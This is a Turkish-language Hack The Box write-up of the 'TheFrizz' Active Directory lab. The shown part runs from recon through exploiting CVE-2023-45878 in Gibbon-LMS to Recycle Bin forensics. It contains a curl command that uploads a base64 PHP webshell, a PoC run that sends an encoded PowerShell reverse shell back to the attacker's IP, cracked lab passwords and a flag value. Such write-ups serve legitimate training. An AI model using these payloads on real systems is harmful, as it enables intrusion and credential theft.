---
title: "Hack The Box — TheFrizz Writeup"
date: "2026-12-12"
tags: ["Active Directory", "CVE-2023-45878", "Gibbon-LMS", "Unauthenticated RCE", "Credential Harvesting", "Recycle Bin Forensics", "7z Extraction", "WAPT", "Base64 Password", "GPO Abuse", "SharpGPOAbuse", "Kerberos", "CRTP"]
excerpt: "Kimlik doğrulaması gerektirmeyen bir Gibbon-LMS dosya yükleme zafiyetiyle (CVE-2023-45878) ilk erişim sağlanan; config dosyasından çekilen veritabanı kimlik bilgileriyle bir kullanıcı hash'inin kırıldığı; Recycle Bin'de kalan bir WAPT yedeğinden sızan parolayla ikinci bir kullanıcının ele geçirildiği ve GPO (Group Policy Object) oluşturma yetkisinin SharpGPOAbuse ile istismar edilerek NT AUTHORITY\\SYSTEM olunan tam Active Directory saldırı zinciri."
read: "19 dk"
---

## 1. Executive Summary

Bu değerlendirmede `frizz.htb` Active Directory ortamına **sıfır kimlik bilgisiyle** başlanmış ve **NT AUTHORITY\SYSTEM** yetkisiyle Domain Controller üzerinde tam kontrol sağlanarak test tamamlanmıştır.

Saldırı zinciri, hedefte çalışan bir **Gibbon-LMS** (açık kaynak okul yönetim sistemi) kurulumunun footer'ındaki versiyon bilgisinin tespit edilmesiyle başlamıştır. Bu versiyona karşı bilinen **CVE-2023-45878** (kimlik doğrulaması gerektirmeyen rastgele dosya yükleme / RCE) zafiyeti, önce manuel bir `curl` isteğiyle doğrulanmış, ardından hazır bir PoC script'iyle tam bir PowerShell reverse shell'e dönüştürülerek **`frizz\w.webservice`** bağlamında komut çalıştırma yeteneği elde edilmiştir. Web uygulamasının `config.php` dosyasından çekilen veritabanı kimlik bilgileriyle Gibbon'ın `gibbonperson` tablosuna erişilmiş, buradan **`f.frizzle`** kullanıcısının SHA256+salt formatındaki parola hash'i çıkarılıp hashcat ile kırılmıştır. Bu kimlik bilgisiyle hem Kerberos (TGT) hem de SSH erişimi sağlanmış ve User Flag ele geçirilmiştir. Dosya sisteminde Recycle Bin'de kalan silinmiş bir **WAPT (Windows Application Packaging Tool) yedeği** (`wapt-backup-sunday.7z`) tespit edilip geri kurtarılmış; arşivden çıkarılan `waptserver.ini` dosyasındaki **base64 ile kodlanmış bir parola**, **`m.schoolbus`** kullanıcısının kimlik bilgisi olarak doğrulanmıştır. `m.schoolbus`'ın **`Group Policy Creator Owners`** grubu üyeliği, yeni bir GPO oluşturup bunu domain köküne (`DC=frizz,DC=htb`) bağlayabilme yetkisi vermiş; **SharpGPOAbuse** aracıyla bu GPO'ya zamanlanmış bir görev (scheduled task) enjekte edilerek, GPO'nun Domain Controller'da **SYSTEM** bağlamında çalışması sağlanmış ve tam bir ters bağlantı (reverse shell) elde edilerek Root Flag'e ulaşılmıştır.

**Kritiklik:** Kritik — zincir, bir web uygulaması zafiyeti, dosya sisteminde unutulmuş bir yedek dosyası ve bir Group Policy yetkisinin kötüye kullanımının birleşimiyle, hiçbir bellek bozulması tabanlı exploit kullanılmadan sıfırdan Domain Controller'da SYSTEM yetkisine ulaşıyor.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `frizzdc.frizz.htb` |
| IP | `10.129.148.49` |
| Domain | `frizz.htb` |
| İşletim Sistemi | Windows (Domain Controller) |
| Rolü | Domain Controller + Web Sunucusu (XAMPP / Gibbon-LMS) |
| Başlangıç Erişimi | Yok (unauthenticated) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Web — Gibbon-LMS footer'ı] → versiyon tespiti
      │ CVE-2023-45878 (kimlik doğrulamasız dosya yükleme)
      ▼
[curl ile manuel PoC] → shell.php → frizz\w.webservice
      │ CVE-2023-45878.py (tam reverse shell)
      ▼
[PowerShell reverse shell — w.webservice]
      │ config.php (DB kimlik bilgileri)
      ▼
[MySQL: gibbonperson tablosu] → f.frizzle hash + salt
      │ hashcat -m 1420 → "Jenni_Luvs_Magic23"
      ▼
[f.frizzle] → Kerberos TGT + SSH erişimi → USER FLAG
      │ Recycle Bin forensics ($RECYCLE.BIN)
      ▼
[wapt-backup-sunday.7z geri kurtarıldı] → 7z extraction
      │ waptserver.ini → wapt_password (base64)
      ▼
[m.schoolbus] → base64 decode → "!suBcig@MehTed!R"
      │ MemberOf → Group Policy Creator Owners
      ▼
[New-GPO + New-GPLink → DC=frizz,DC=htb]
      │ SharpGPOAbuse --addcomputertask
      ▼
[gpupdate /force → GPO, SYSTEM bağlamında çalıştı]
      │ reverse shell (nc listener)
      ▼
NT AUTHORITY\SYSTEM → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

**Hostname çözümlemesi:**

```bash
nxc smb 10.129.148.49 --generate-hosts-file hosts
```
```text
SMB         10.129.148.49   445    frizzdc          [*]  x64 (name:frizzdc) (domain:frizz.htb) (signing:True) (SMBv1:None) (NTLM:False)
```

```bash
echo "10.129.148.49 frizzdc frizzdc.frizz.htb frizz.htb" >> /etc/hosts
```

**Nmap taraması:**

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.148.49 -oN nmap.txt
```
```text
PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-12 20:21:06Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: frizz.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: frizz.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
62204/tcp open  msrpc         Microsoft Windows RPC
62216/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: FRIZZDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Yorum:** Klasik Domain Controller portlarının (88, 389, 445) yanında **22/tcp SSH** (Windows için OpenSSH) açık — bu, ilerleyen aşamalarda kimlik bilgisi bulduğumuzda alternatif bir erişim yolu olacak. HTTP portu nmap çıktısında doğrudan görünmese de web sunucusu ayrıca keşfedildi; `http://frizzdc.frizz.htb/home/` adresine yöneliyoruz.

**Dizin taraması:**

```bash
feroxbuster -u http://frizzdc.frizz.htb/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt
```
```text
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://frizzdc.frizz.htb/
 🚩  In-Scope Url          │ frizzdc.frizz.htb
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
403      GET        9l       30w      306c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       33w      303c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
302      GET        9l       28w      321c http://frizzdc.frizz.htb/ => http://frizzdc.frizz.htb/home/
301      GET        9l       30w      345c http://frizzdc.frizz.htb/home => http://frizzdc.frizz.htb/home/
301      GET        9l       30w      348c http://frizzdc.frizz.htb/home/js => http://frizzdc.frizz.htb/home/js/
301      GET        9l       30w      351c http://frizzdc.frizz.htb/home/fonts => http://frizzdc.frizz.htb/home/fonts/
301      GET        9l       30w      352c http://frizzdc.frizz.htb/home/images => http://frizzdc.frizz.htb/home/images/
301      GET        9l       30w      349c http://frizzdc.frizz.htb/home/css => http://frizzdc.frizz.htb/home/css/
[####################] - 7m    159517/159517  0s      found:6       errors:11769  
[####################] - 6m     26584/26584   69/s    http://frizzdc.frizz.htb/ 
[####################] - 7m     26584/26584   68/s    http://frizzdc.frizz.htb/home/ 
[####################] - 7m     26584/26584   68/s    http://frizzdc.frizz.htb/home/images/ 
[####################] - 6m     26584/26584   69/s    http://frizzdc.frizz.htb/home/js/ 
[####################] - 6m     26584/26584   69/s    http://frizzdc.frizz.htb/home/css/ 
```

**Yorum:** Dizin taraması çok bir şey vermedi — `/home/` sayfası dışında gizli bir dizin yok. SMB tarafına odaklanıyoruz.

**Anonim/Null SMB denemesi:**

```bash
nxc smb 10.129.148.49 -u '' -p ''
```
```text
SMB         10.129.148.49   445    frizzdc          [*]  x64 (name:frizzdc) (domain:frizz.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.148.49   445    frizzdc          [-] frizz.htb\: STATUS_NOT_SUPPORTED 
```

```bash
nxc smb 10.129.148.49 -u '' -p '' -k
```
```text
SMB         10.129.148.49   445    frizzdc          [*]  x64 (name:frizzdc) (domain:frizz.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         10.129.148.49   445    frizzdc          [-] CCache Error: invalid principal syntax
```

**Önemli gözlem:** `NTLM:False` — bu ortamda **NTLM authentication devre dışı**, yalnızca Kerberos kabul ediliyor. Bu, ilerleyen tüm kimlik doğrulama adımlarında `-k` (Kerberos) bayrağını kullanmamız gerektiği anlamına geliyor. SMB tarafından da bir şey çıkmadı, web sayfasına geri dönüyoruz.

---

### 4.2 Bulgu #1 — Gibbon-LMS Footer'ından Versiyon Sızıntısı ve CVE-2023-45878

Sitenin en altında şu bilgi bulunuyor:

```text
Powered by Gibbon v25.0.00 | © Ross Parker 2010-2026
Created under the GNU GPL at ICHK | Credits | Translators
```

**Yorum:** `Gibbon v25.0.00` açıkça belirtilmiş. Gibbon-LMS, bilinen CVE'leri olan açık kaynak bir okul yönetim sistemi; bu versiyonu araştırdığımızda **CVE-2023-45878** karşımıza çıkıyor — `Gibbon-LMS` üzerinde **kimlik doğrulaması olmadan** PHP dosyası yükleyip komut çalıştırmayı sağlayan bir zafiyet. En pratik doğrulama yöntemi `curl` ile manuel bir istek atmak.

**Manuel doğrulama — webshell yükleme:**

```bash
curl -X POST 'http://frizzdc.frizz.htb/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php' \
--data-urlencode "img=image/png;shell,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+" \
-d 'path=shell.php' \
-d 'gibbonPersonID=0000000001'
```
```text
shell.php
```

**Komut çalıştırma testi:**

```bash
curl http://frizzdc.frizz.htb/Gibbon-LMS/shell.php?cmd=whoami
```
```text
frizz\w.webservice
```

**Etki:** Kimlik doğrulaması olmadan, `img` parametresine base64 ile kodlanmış bir PHP webshell payload'ı (`PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+` → `<?php system($_GET['cmd']); ?>`) gömülerek, `path` parametresiyle istenen dosya adıyla (`shell.php`) sunucuya yazdırılabiliyor. Bu bize `frizz\w.webservice` bağlamında komut çalıştırma yeteneği veriyor.

---

### 4.3 Bulgu #2 — Tam Reverse Shell'e Geçiş (PoC Script ile)

Manuel doğrulama başarılı olduğuna göre, daha kararlı bir reverse shell için hazır bir PoC script kullanıyoruz:

```bash
git clone https://github.com/davidzzo23/CVE-2023-45878.git
cd CVE-2023-45878
```

**Listener'ın başlatılması:**

```bash
rlwrap nc -lvnp 4444
```
```text
listening on [any] 4444 ...
```

**Exploit'in çalıştırılması:**

```bash
python3 CVE-2023-45878.py -t frizzdc.frizz.htb -s -i 10.10.14.24 -p 4444
```
```text
[+] Uploading web shell as tgcxqaaq.php...
[+] Upload successful.
[+] Sending PowerShell reverse shell payload to http://frizzdc.frizz.htb/Gibbon-LMS/tgcxqaaq.php
[*] Make sure your listener is running: nc -lvnp 4444
[+] Executing command on: http://frizzdc.frizz.htb/Gibbon-LMS/tgcxqaaq.php?cmd=powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand CgAgACAAIAAgACQAYwBsAGkAZQBuAHQAIAA9ACAATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBTAG8AYwBrAGUAdABzAC4AVABDAFAAQwBsAGkAZQBuAHQAKAAiADEAMAAuADEAMAAuADEANAAuADIANAAiACwANAA0ADQANAApADsACgAgACAAIAAgACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AAoAIAAgACAAIABbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AAoAIAAgACAAIAB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsACgAgACAAIAAgACAAIAAgACAAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsACgAgACAAIAAgACAAIAAgACAAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAKACAAIAAgACAAIAAgACAAIAAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACcAUABTACAAJwAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACcAPgAgACcAOwAKACAAIAAgACAAIAAgACAAIAAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7AAoAIAAgACAAIAAgACAAIAAgACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAKACAAIAAgACAAIAAgACAAIAAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQA7AAoAIAAgACAAIAB9AAoAIAAgACAAIAAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQAKACAAIAAgACAA
[!] Error connecting to web shell: HTTPConnectionPool(host='frizzdc.frizz.htb', port=80): Read timed out. (read timeout=5)
```

**Yorum:** Script'in HTTP bağlantısı timeout ile sonuçlandı ama bu beklenen bir davranış — PowerShell payload zaten tetiklenip çalışmaya başladı, script sadece HTTP isteğinin cevabını bekleyip zaman aşımına uğradı. Listener'ımıza bakıyoruz:

```bash
rlwrap nc -lvnp 4444
```
```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.148.49] 64564
whoami
frizz\w.webservice
PS C:\xampp\htdocs\Gibbon-LMS>
```

**Etki:** Tam etkileşimli bir PowerShell reverse shell elde edildi, `frizz\w.webservice` bağlamında.

---

### 4.4 Bulgu #3 — config.php'den Veritabanı Kimlik Bilgilerinin Çıkarılması

```powershell
cat config.php
```
```text
/*
Gibbon, Flexible & Open School System
Copyright (C) 2010, Ross Parker

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
GNU General Public License for more details.

You should have received a copy of the GNU General Public License
along with this program.  If not, see <http://www.gnu.org/licenses/>.
*/

/**
 * Sets the database connection information.
 * You can supply an optional $databasePort if your server requires one.
 */
$databaseServer = 'localhost';
$databaseUsername = 'MrGibbonsDB';
$databasePassword = 'MisterGibbs!Parrot!?1';
$databaseName = 'gibbon';

/**
 * Sets a globally unique id, to allow multiple installs on a single server.
 */
$guid = '7y59n5xz-uym-ei9p-7mmq-83vifmtyey2';

/**
 * Sets system-wide caching factor, used to balance performance and freshness.
 * Value represents number of page loads between cache refresh.
 * Must be positive integer. 1 means no caching.
 */
$caching = 10;
```

**Etki:** Veritabanı kimlik bilgileri açık metin olarak çekildi: **`MrGibbonsDB : MisterGibbs!Parrot!?1`**. Web uygulamalarının config dosyalarında saklanan DB kimlik bilgileri, bir RCE sonrası neredeyse her zaman ilk bakılacak yerdir.

---

### 4.5 Bulgu #4 — MySQL Üzerinden Kullanıcı Hash'inin Çekilmesi

```powershell
./mysql.exe -u MrGibbonsDB -p"MisterGibbs!Parrot!?1" -e "use gibbon; SELECT * FROM gibbonperson;"
```
```text
gibbonPersonID  title   surname firstName       preferredName   officialName    nameInCharacters        gender  username        passwordStrong      passwordStrongSalt      passwordForceReset      status  canLogin        gibbonRoleIDPrimary     gibbonRoleIDAll dob     email   emailAlternate      image_240       lastIPAddress   lastTimestamp   lastFailIPAddress       lastFailTimestamp       failCount       address1   address1District address1Country address2        address2District        address2Country phone1Type      phone1CountryCode       phone1  phone3Type  phone3CountryCode       phone3  phone2Type      phone2CountryCode       phone2  phone4Type      phone4CountryCode       phone4  website     languageFirst   languageSecond  languageThird   countryOfBirth  birthCertificateScan    ethnicity       religion        profession employer jobTitle        emergency1Name  emergency1Number1       emergency1Number2       emergency1Relationship  emergency2Name  emergency2Number1   emergency2Number2       emergency2Relationship  gibbonHouseID   studentID       dateStart       dateEnd gibbonSchoolYearIDClassOf  lastSchool       nextSchool      departureReason transport       transportNotes  calendarFeedPersonal    viewCalendarSchool      viewCalendarPersonal        viewCalendarSpaceBooking        gibbonApplicationFormID lockerNumber    vehicleRegistration     personalBackground      messengerLastRead   privacy dayType gibbonThemeIDPersonal   gibboni18nIDPersonal    studentAgreements       googleAPIRefreshToken   microsoftAPIRefreshToken    genericAPIRefreshToken  receiveNotificationEmails       mfaSecret       mfaToken        cookieConsent   fields
0000000001      Ms.     Frizzle Fiona   Fiona   Fiona Frizzle           Unspecified     f.frizzle       067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03    /aACFhikmNopqrRTVz2489  N       Full    Y       001     001     NULL    f.frizzle@frizz.htb     NULL    NULL::1     2024-10-29 09:28:59     NULL    NULL    0                                                                                          NULL             NULL    NULL    NULL                                                    Y       Y       N       NULL                       NULL     NULL    NULL    NULL    NULL    NULL                            Y       NULL    NULL    NULL
```

**Etki:** Tablodan, AD'deki `f.frizzle` kullanıcısına karşılık gelen hesabın parola hash'i ve salt değeri çıkarıldı:

- **username:** `f.frizzle`
- **passwordStrong:** `067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03`
- **passwordStrongSalt:** `/aACFhikmNopqrRTVz2489`

Gibbon-LMS, parolaları `sha256(salt + password)` formatında saklıyor — bu, hashcat'in **mode 1420** ile tam olarak eşleşiyor.

**Hash'in kırılması:**

```bash
hashcat -m 1420 -a 0 frizzle_hash.txt /usr/share/wordlists/rockyou.txt
```
```text
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12400F, 1872/3745 MB (1872 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (3011 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03:/aACFhikmNopqrRTVz2489:Jenni_Luvs_Magic23

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1420 (sha256($salt.$pass))
Hash.Target......: 067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff...Vz2489
Time.Started.....: Sat Dec 12 08:58:20 2026 (6 secs)
Time.Estimated...: Sat Dec 12 08:58:26 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1794.0 kH/s (0.47ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 11022336/14344385 (76.84%)
Rejected.........: 0/11022336 (0.00%)
Restore.Point....: 11018240/14344385 (76.81%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: JessdoG1 -> JazIris@@
Hardware.Mon.#01.: Util: 28%

Started: Sat Dec 12 08:58:09 2026
Stopped: Sat Dec 12 08:58:28 2026
```

**Kırılan kimlik bilgisi:** `f.frizzle : Jenni_Luvs_Magic23`

---

### 4.6 Bulgu #5 — Kerberos Kimlik Doğrulaması ve SSH ile User Flag

Ortamın yalnızca Kerberos kabul ettiğini (`NTLM:False`) daha önce tespit etmiştik. Önce Kali'nin saatini DC ile senkronize ediyoruz (Kerberos'un saat toleransı dar olduğundan bu adım kritik):

```bash
sudo ntpdate frizzdc.frizz.htb
```
```text
2026-12-12 16:03:48.667136 (-0500) +0.009845 +/- 0.063665 frizzdc.frizz.htb 10.129.148.49 s1 no-leap
```

**Kimlik bilgisinin Kerberos üzerinden doğrulanması:**

```bash
nxc smb frizzdc.frizz.htb -u f.frizzle -p 'Jenni_Luvs_Magic23' -k
```
```text
SMB         frizzdc.frizz.htb 445    frizzdc          [*]  x64 (name:frizzdc) (domain:frizz.htb) (signing:True) (SMBv1:None) (NTLM:False)
SMB         frizzdc.frizz.htb 445    frizzdc          [+] frizz.htb\f.frizzle:Jenni_Luvs_Magic23 
```

**`kinit` ile TGT alımı:**

```bash
kinit f.frizzle@FRIZZ.HTB
```
```text
Password for f.frizzle@FRIZZ.HTB: 
```

```bash
klist
```
```text
Ticket cache: FILE:/tmp/krb5cc_0
Default principal: f.frizzle@FRIZZ.HTB

Valid starting       Expires              Service principal
12/12/2026 16:05:00  12/13/2026 02:05:00  krbtgt/FRIZZ.HTB@FRIZZ.HTB
        renew until 12/13/2026 16:04:53
```

**Not:** `kinit`, Kali'nin `FRIZZ.HTB` realm'indeki KDC'ye kimlik doğrulama isteği göndererek `f.frizzle` için bir **TGT (Ticket Granting Ticket)** almamızı sağladı. `krbtgt/FRIZZ.HTB@FRIZZ.HTB` servis prensibi, Kerberos kimlik doğrulamasının başarılı olduğunun kanıtı.

**Alternatif yöntem — impacket ile TGT alımı (aynı sonuca ulaşan başka bir yol):**

```bash
impacket-getTGT FRIZZ.HTB/f.frizzle:'Jenni_Luvs_Magic23' -dc-ip 10.129.148.49
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in f.frizzle.ccache
```

```bash
export KRB5CCNAME=f.frizzle.ccache
```

```bash
klist
```
```text
Ticket cache: FILE:f.frizzle.ccache
Default principal: f.frizzle@FRIZZ.HTB

Valid starting       Expires              Service principal
12/12/2026 16:06:55  12/13/2026 02:06:55  krbtgt/FRIZZ.HTB@FRIZZ.HTB
        renew until 12/13/2026 16:06:55
```

**SSH ile Kerberos tabanlı erişim:**

```bash
ssh -k f.frizzle@frizzdc.frizz.htb
```
```text
The authenticity of host 'frizzdc.frizz.htb (10.129.148.49)' can't be established.
ED25519 key fingerprint is: SHA256:667C2ZBnjXAV13iEeKUgKhu6w5axMrhU346z2L2OE7g
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'frizzdc.frizz.htb' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html

PS C:\Users\f.frizzle>
```

**Etki:** `-k` bayrağı, SSH istemcisine mevcut Kerberos TGT'yi kullanarak (GSSAPI) kimlik doğrulamasını söylüyor, parola tekrar girmeye gerek kalmıyor. Artık `f.frizzle` olarak tam bir PowerShell erişimimiz var.

**User Flag:**

```powershell
cd Desktop
ls
```
```text
    Directory: C:\Users\f.frizzle\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar--          12/12/2026 12:19 PM             34 user.txt
```

```powershell
cat user.txt
```
```text
cb53810d5ed5fa4e54f02867cab6b43e
```

**User Flag:** `cb53810d5ed5fa4e54f02867cab6b43e`

---

### 4.7 Bulgu #6 — Recycle Bin Forensics: Silinmiş WAPT Yedeğinin Bulunması

Dosya sisteminde ek loot aramak için `$RECYCLE.BIN` klasörünü kontrol ediyoruz:

```powershell
cd ../../..
cd '$RECYCLE.BIN'
ls -force
```
```text
    Directory: C:\$RECYCLE.BIN

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d--hs          10/29/2024  7:31 AM                S-1-5-21-2386970044-1145388522-2932701813-1103
```

```powershell
cd .\S-1-5-21-2386970044-1145388522-2932701813-1103\
ls
```
```text
    Directory: C:\$RECYCLE.BIN\S-1-5-21-2386970044-1145388522-2932701813-1103

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a---          10/29/2024  7:31 AM            148 $IE2XMEG.7z
-a---          10/24/2024  9:16 PM       30416987 $RE2XMEG.7z
```

**Yorum:** Windows Recycle Bin, her silinen dosya için ikili bir yapı kullanır: `$R...` gerçek dosya içeriğini, `$I...` ise orijinal dosya yolu, boyutu ve silinme zamanı gibi metadata'yı tutar. `$I` dosyasını inceleyerek orijinal dosya adını ve yolunu öğreniyoruz:

```powershell
format-hex '.\$IE2XMEG.7z'
```
```text
   Label: C:\$RECYCLE.BIN\S-1-5-21-2386970044-1145388522-2932701813-1103\$IE2XMEG.7z

          Offset Bytes                                           Ascii
                 00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F
          ------ ----------------------------------------------- -----
0000000000000000 02 00 00 00 00 00 00 00 5B 20 D0 01 00 00 00 00 ·       [ Ð·
0000000000000010 00 16 97 32 0F 2A DB 01 3C 00 00 00 43 00 3A 00  ··2·*Û·<   C :
0000000000000020 5C 00 55 00 73 00 65 00 72 00 73 00 5C 00 66 00 \ U s e r s \ f
0000000000000030 2E 00 66 00 72 00 69 00 7A 00 7A 00 6C 00 65 00 . f r i z z l e
0000000000000040 5C 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 \ A p p D a t a
0000000000000050 5C 00 4C 00 6F 00 63 00 61 00 6C 00 5C 00 54 00 \ L o c a l \ T
0000000000000060 65 00 6D 00 70 00 5C 00 77 00 61 00 70 00 74 00 e m p \ w a p t
0000000000000070 2D 00 62 00 61 00 63 00 6B 00 75 00 70 00 2D 00 - b a c k u p -
0000000000000080 73 00 75 00 6E 00 64 00 61 00 79 00 2E 00 37 00 s u n d a y . 7
0000000000000090 7A 00 00 00                                     z
```

**Hex çıktısını daha okunabilir hale getirmek için `$I` dosyasının yapısını manuel parse ediyoruz:**

```powershell
$bytes = [System.IO.File]::ReadAllBytes('C:\$RECYCLE.BIN\S-1-5-21-2386970044-1145388522-2932701813-1103\$IE2XMEG.7z')
[BitConverter]::ToInt64($bytes, 8)
```
```text
30416987
```

```powershell
[datetime]::FromFileTimeUtc([BitConverter]::ToInt64($bytes, 16))
```
```text
Tuesday, October 29, 2024 2:31:09 PM
```

```powershell
[BitConverter]::ToInt32($bytes, 24)
```
```text
60
```

```powershell
[System.Text.Encoding]::Unicode.GetString($bytes, 28, 120)
```
```text
C:\Users\f.frizzle\AppData\Local\Temp\wapt-backup-sunday.7z
```

**Etki:** Dosyanın orijinal adı ve boyutu doğrulandı — **`wapt-backup-sunday.7z`**, 30.416.987 byte. `$I` dosyasının offset 8'inde dosya boyutu, offset 16'da silinme zamanı (Windows FILETIME formatında), offset 24'te dosya yolunun karakter uzunluğu ve offset 28'den itibaren Unicode kodlanmış tam yol bulunuyor — klasik Recycle Bin `$I` dosya formatı.

